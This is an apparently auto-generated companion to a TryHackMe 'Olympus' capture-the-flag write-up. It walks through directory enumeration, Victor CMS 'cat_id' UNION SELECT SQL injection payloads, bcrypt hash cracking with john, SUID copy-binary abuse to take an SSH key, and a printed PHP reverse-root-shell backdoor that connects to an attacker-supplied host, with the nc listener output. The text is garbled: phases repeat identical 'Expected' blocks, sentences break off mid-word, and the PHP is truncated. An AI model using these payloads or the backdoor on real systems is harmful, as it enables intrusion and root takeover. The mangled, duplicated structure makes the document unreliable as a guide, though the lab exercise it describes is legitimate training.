# Olympus

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B4F003DE48F65D18`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Olympus/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Olympus/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Olympus room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Olympus room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Olympus and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP Port:
- HTTP Port: (command 2)
- HTTP Port: (command 3)
- www-data to zeus:

## Tools

feroxbuster, dirb, netcat, python, file, john

## Phases

### analysis: HTTP Port:

In the index page of http://olympus.thm, we can see "The old version of the website is still accessible on this domain.". Maybe we could find a directory that contains the old version of the website?? Let's try to find that via feroxbuster to enumerate any hidden directory! Feroxbuster Result: As we can see, we see /~webmaster/ and /static/. The /~webmaster/ directory seems interesting. Looks like the old version of the website is using Victor CMS. Let's use searchsploit to find public exploits.

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# searchsploit victor cms         
---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
Victor CMS 1.0 - 'add_user' Persistent Cross-Site Scripting                       | php/webapps/48511.txt
Victor CMS 1.0 - 'cat_id' SQL Injection                                           | php/webapps/48485.txt
Victor CMS 1.0 - 'comment_author' Persistent Cross-Site Scripting                 | php/webapps/48484.txt
Victor CMS 1.0 - 'post' SQL Injection                                             | php/webapps/48451.txt
Victor CMS 1.0 - 'Search' SQL Injection                                           | php/webapps/48734.txt
Victor CMS 1.0 - 'user_firstname' Persistent Cro

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# feroxbuster -u http://olympus.thm/ -w /usr/share/wordlists/dirb/common.txt -e -t 100 -o ferox
[...]
403      GET        9l       28w      276c http://olympus.thm/.htaccess
403      GET        9l       28w      276c http://olympus.thm/.hta
200      GET      459l      923w     8825c http://olympus.thm/static/style.css
301      GET        9l       28w      315c http://olympus.thm/~webmaster => http://olympus.thm/~webmaster/
200      GET       58l      155w     2209c http://olympus.thm/static/images/watermelon.svg
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.hta
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.htaccess
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.htpasswd
403      GET        9l       28w      276c http://olympus.thm/.htpasswd
301      GET        9l       28w      321c http://olympus.thm/~webmaster/admin => http://olympus.thm/~webmaster/admin/
403    
...
prometheus:$2y$10$[Redacted]
root:$2y$10$[Redacted]
zeus:$2y$10$[Redacted]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt prometheus.hash
[...]
[Re

### analysis: HTTP Port: (command 2)

In the index page of http://olympus.thm, we can see "The old version of the website is still accessible on this domain.". Maybe we could find a directory that contains the old version of the website?? Let's try to find that via feroxbuster to enumerate any hidden directory! Feroxbuster Result: As we can see, we see /~webmaster/ and /static/. The /~webmaster/ directory seems interesting. Looks like the old version of the website is using Victor CMS. Let's use searchsploit to find public exploits.

Documented artifact:
Description: The GET parameter 'category.php?cat_id=' is vulnerable to SQL Injection

Payload: UNION+SELECT+1,2,VERSION(),DATABASE(),5,6,7,8,9,10+--

http://localhost/category.php?cat_id=-1+UNION+SELECT+1,2,VERSION(),DATABASE(),5,6,7,8,9,10+--

By exploiting the SQL Injection vulnerability by using the mentioned payload, an attacker will be able to retrieve the database name and version of mysql running on the server.

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# feroxbuster -u http://olympus.thm/ -w /usr/share/wordlists/dirb/common.txt -e -t 100 -o ferox
[...]
403      GET        9l       28w      276c http://olympus.thm/.htaccess
403      GET        9l       28w      276c http://olympus.thm/.hta
200      GET      459l      923w     8825c http://olympus.thm/static/style.css
301      GET        9l       28w      315c http://olympus.thm/~webmaster => http://olympus.thm/~webmaster/
200      GET       58l      155w     2209c http://olympus.thm/static/images/watermelon.svg
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.hta
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.htaccess
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.htpasswd
403      GET        9l       28w      276c http://olympus.thm/.htpasswd
301      GET        9l       28w      321c http://olympus.thm/~webmaster/admin => http://olympus.thm/~webmaster/admin/
403    
...
prometheus:$2y$10$[Redacted]
root:$2y$10$[Redacted]
zeus:$2y$10$[Redacted]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt prometheus.hash
[...]
[Re

### analysis: HTTP Port: (command 3)

In the index page of http://olympus.thm, we can see "The old version of the website is still accessible on this domain.". Maybe we could find a directory that contains the old version of the website?? Let's try to find that via feroxbuster to enumerate any hidden directory! Feroxbuster Result: As we can see, we see /~webmaster/ and /static/. The /~webmaster/ directory seems interesting. Looks like the old version of the website is using Victor CMS. Let's use searchsploit to find public exploits.

Documented artifact:
http://olympus.thm/~webmaster/category.php?cat_id=-NULL+UNION+SELECT+NULL,NULL,concat(schema_name),NULL,NULL,NULL,NULL,NULL,NULL,NULL+%20FROM%20information_schema.schemata--

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# feroxbuster -u http://olympus.thm/ -w /usr/share/wordlists/dirb/common.txt -e -t 100 -o ferox
[...]
403      GET        9l       28w      276c http://olympus.thm/.htaccess
403      GET        9l       28w      276c http://olympus.thm/.hta
200      GET      459l      923w     8825c http://olympus.thm/static/style.css
301      GET        9l       28w      315c http://olympus.thm/~webmaster => http://olympus.thm/~webmaster/
200      GET       58l      155w     2209c http://olympus.thm/static/images/watermelon.svg
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.hta
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.htaccess
403      GET        9l       28w      276c http://olympus.thm/~webmaster/.htpasswd
403      GET        9l       28w      276c http://olympus.thm/.htpasswd
301      GET        9l       28w      321c http://olympus.thm/~webmaster/admin => http://olympus.thm/~webmaster/admin/
403    
...
prometheus:$2y$10$[Redacted]
root:$2y$10$[Redacted]
zeus:$2y$10$[Redacted]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt prometheus.hash
[...]
[Re

### analysis: www-data to zeus:

By enumerating manually, we can found that the /usr/bin/cputils binary has a SUID sticky bit. cputils binary Hmm... Looks like it's copying file? Also, the binary is owned by zeus. We also found that user zeus has .ssh directory, but www-data couldn't access. Since the /usr/bin/cputils has a SUID sticky bit, we can copy zeus's SSH private key, then we can use his private key to SSH into zeus!! Let's do this! Copy zeus's private SSH key: Unfortunately, zeus's private SSH key has a passphrase. But

**Expected:** www-data@olympus:/$ find / -perm -4000 2>/dev/null
[...]
/usr/bin/cputils
[...]
...
www-data@olympus:/$ ls -lah /usr/bin/cputils
-rwsr-xr-x 1 zeus zeus 18K Apr 18 09:27 /usr/bin/cputils

www-data@olympus:/$ /usr/bin/cputils
  ____ ____        _   _ _     
 / ___|  _ \ _   _| |_(_) |___ 
| |   | |_) | | | | __| | / __|
| |___|  __/| |_| | |_| | \__ \
 \____|_|    \__,_|\__|_|_|___/
                               
Enter the Name of Source File: /etc/passwd

Enter the Name of Target File: /tmp/passwd

File copied successfully.

www-data@olympus:/$ ls -lah /tmp
[...]
-rw-rw-rw-  1 zeus www-data 1.9K Jul 20 08:23 passwd
...
www-data@olympus:/home/zeus$ ls -lah
[...]
lrwxrwxrwx 1 root root    9 Mar 23 08:58 .bash_history -> /dev/null
-rw-r--r-- 1 zeus zeus  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 zeus zeus 3.7K Feb 25  2020 .bashrc
drwx------ 2 zeus zeus 4.0K Mar 22 15:13 .cache
drwx------ 3 zeus zeus 4.0K Apr 14 09:56 .gnupg
drwxrwxr-x 3 zeus zeus 4.0K Mar 23 08:33 .local
-rw-r--r-- 1 zeus zeus  807 Feb 25  2020 .profile
drwx------ 2 zeus zeus 4.0K Apr 14 10:35 .ssh
-rw-r--r-- 1 zeus zeus    0 Mar 22 15:13 .sudo_as_admin_successful
drwx------ 3 zeus zeus 4.0K Apr 14 09:56 snap
-rw-rw

### analysis: zeus to root:

By enumerating manually, we can find that in the webroot (/var/www/html) directory has a weird directory called 0aB44fdS3eDnLkpsz3deGv8TttR4sc, and it's accessible to user root and group zeus! Hmm... Weird. Let's see what the VIGQFQFMYOST.php doing. VIGQFQFMYOST.php: Snodew reverse root shell backdoor?? Let's use our browser to browse that PHP website. http://10.10.xxx.xxx/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php It requires a password. However, in the VIGQFQFMYOST.php, we can see it's pa

```php
Password: ');

set_time_limit(0);

$host = htmlspecialchars("$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]", ENT_QUOTES, "UTF-8");
if(!isset($_GET["ip"]) || !isset($_GET["port"])) die("snodew reverse root shell backdoorUsage:Locally: nc -vlp [port]Remote: $host?ip=[destination of listener]&port=[listening port]");
$ip = $_GET["ip"]; $port = $_GET["port"];

$write_a = null;
$error_a = null;

$suid_bd = "/lib/defended/libc.so.99";
$shell = "uname -a; w; $suid_bd";

chdir("/"); umask(0);
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if(!$sock) die("couldn't open socket");

$fdspec = array(0 => array("pipe", "r"), 1 => array("pipe", "w"), 2 => array("pipe", "w"));
$proc = proc_open($shell, $fdspec, $pipes);

if(!is_resource($proc)) die();

for($x=0;$x
```

**Expected:** zeus@olympus:/var/www/html$ ls -lahR
.:
total 28K
drwxr-xr-x 3 www-data www-data 4.0K May  1 09:01 .
drwxr-xr-x 5 root     root     4.0K Mar 22 16:52 ..
drwxrwx--x 2 root     zeus     4.0K Jul 15 20:55 0aB44fdS3eDnLkpsz3deGv8TttR4sc
-rwxr-xr-x 1 root     root      11K Apr 18 17:18 index.html.old
-rwxr-xr-x 1 root     root       57 Apr 18 17:20 index.php

./0aB44fdS3eDnLkpsz3deGv8TttR4sc:
total 12K
drwxrwx--x 2 root     zeus     4.0K Jul 15 20:55 .
drwxr-xr-x 3 www-data www-data 4.0K May  1 09:01 ..
-rwxr-xr-x 1 root     zeus        0 Apr 14 09:54 index.html
-rwxr-xr-x 1 root     zeus     1.6K Jul 15 20:55 VIGQFQFMYOST.php
...
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [Redacted] from (UNKNOWN) [{target_ip}] 35054
Linux olympus 5.4.0-109-generic #123-Ubuntu SMP Fri Apr 8 09:10:54 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
 08:44:05 up 35 min,  1 user,  load average: 0.00, 0.00, 0.10
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
zeus     pts/4    {target_ip}     08:43   13.00s  0.04s  0.04s -bash
python3 -c "import pty;pty.spawn('/bin/bash')"
root@olympus:/# whoami; id; hostname; ip a
whoami; id; hostname; ip a
ro

### analysis: zeus to root: (command 2)

By enumerating manually, we can find that in the webroot (/var/www/html) directory has a weird directory called 0aB44fdS3eDnLkpsz3deGv8TttR4sc, and it's accessible to user root and group zeus! Hmm... Weird. Let's see what the VIGQFQFMYOST.php doing. VIGQFQFMYOST.php: Snodew reverse root shell backdoor?? Let's use our browser to browse that PHP website. http://10.10.xxx.xxx/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php It requires a password. However, in the VIGQFQFMYOST.php, we can see it's pa

Documented artifact:
root@olympus:/# cat /root/root.flag
                    ### Congrats !! ###

                            (
                .            )        )
                         (  (|              .
                     )   )\/ ( ( (
             *  (   ((  /     ))\))  (  )    )
           (     \   )\(          |  ))( )  (|
           >)     ))/   |          )/  \((  ) \
           (     (      .        -.     V )/   )(    (
            \   /     .   \            .       \))   ))
              )(      (  | |   )            .    (  /
             )(    ,'))     \ /          \( `.    )
             (\>  ,'/__      ))            __`.  /
            ( \   | /  ___   ( \/     ___   \ | ( (
             \.)  |/  /   \__      __/   \   \|  ))
            .  \. |>  \      | __ |      /    :  |  ~V+-I_I_I-+V~  |  : (.
                 (  \:  T\   _     _   /T  : ./
                  \  :    T^T T-+-T T^T    ;<

**Expected:** zeus@olympus:/var/www/html$ ls -lahR
.:
total 28K
drwxr-xr-x 3 www-data www-data 4.0K May  1 09:01 .
drwxr-xr-x 5 root     root     4.0K Mar 22 16:52 ..
drwxrwx--x 2 root     zeus     4.0K Jul 15 20:55 0aB44fdS3eDnLkpsz3deGv8TttR4sc
-rwxr-xr-x 1 root     root      11K Apr 18 17:18 index.html.old
-rwxr-xr-x 1 root     root       57 Apr 18 17:20 index.php

./0aB44fdS3eDnLkpsz3deGv8TttR4sc:
total 12K
drwxrwx--x 2 root     zeus     4.0K Jul 15 20:55 .
drwxr-xr-x 3 www-data www-data 4.0K May  1 09:01 ..
-rwxr-xr-x 1 root     zeus        0 Apr 14 09:54 index.html
-rwxr-xr-x 1 root     zeus     1.6K Jul 15 20:55 VIGQFQFMYOST.php
...
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [Redacted] from (UNKNOWN) [{target_ip}] 35054
Linux olympus 5.4.0-109-generic #123-Ubuntu SMP Fri Apr 8 09:10:54 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
 08:44:05 up 35 min,  1 user,  load average: 0.00, 0.00, 0.10
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
zeus     pts/4    {target_ip}     08:43   13.00s  0.04s  0.04s -bash
python3 -c "import pty;pty.spawn('/bin/bash')"
root@olympus:/# whoami; id; hostname; ip a
whoami; id; hostname; ip a
ro

### analysis: zeus to root: (command 3)

By enumerating manually, we can find that in the webroot (/var/www/html) directory has a weird directory called 0aB44fdS3eDnLkpsz3deGv8TttR4sc, and it's accessible to user root and group zeus! Hmm... Weird. Let's see what the VIGQFQFMYOST.php doing. VIGQFQFMYOST.php: Snodew reverse root shell backdoor?? Let's use our browser to browse that PHP website. http://10.10.xxx.xxx/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php It requires a password. However, in the VIGQFQFMYOST.php, we can see it's pa

Documented artifact:
root@olympus:/# grep -orE '<REDACTED_FLAG>'
root/root.flag:<REDACTED_FLAG>
home/zeus/user.flag:<REDACTED_FLAG>
Redacted/path:<REDACTED_FLAG>

**Expected:** zeus@olympus:/var/www/html$ ls -lahR
.:
total 28K
drwxr-xr-x 3 www-data www-data 4.0K May  1 09:01 .
drwxr-xr-x 5 root     root     4.0K Mar 22 16:52 ..
drwxrwx--x 2 root     zeus     4.0K Jul 15 20:55 0aB44fdS3eDnLkpsz3deGv8TttR4sc
-rwxr-xr-x 1 root     root      11K Apr 18 17:18 index.html.old
-rwxr-xr-x 1 root     root       57 Apr 18 17:20 index.php

./0aB44fdS3eDnLkpsz3deGv8TttR4sc:
total 12K
drwxrwx--x 2 root     zeus     4.0K Jul 15 20:55 .
drwxr-xr-x 3 www-data www-data 4.0K May  1 09:01 ..
-rwxr-xr-x 1 root     zeus        0 Apr 14 09:54 index.html
-rwxr-xr-x 1 root     zeus     1.6K Jul 15 20:55 VIGQFQFMYOST.php
...
┌──(root💀nam)-[~/ctf/thm/ctf/Olympus]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [Redacted] from (UNKNOWN) [{target_ip}] 35054
Linux olympus 5.4.0-109-generic #123-Ubuntu SMP Fri Apr 8 09:10:54 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
 08:44:05 up 35 min,  1 user,  load average: 0.00, 0.00, 0.10
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
zeus     pts/4    {target_ip}     08:43   13.00s  0.04s  0.04s -bash
python3 -c "import pty;pty.spawn('/bin/bash')"
root@olympus:/# whoami; id; hostname; ip a
whoami; id; hostname; ip a
ro

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Olympus/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Olympus/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
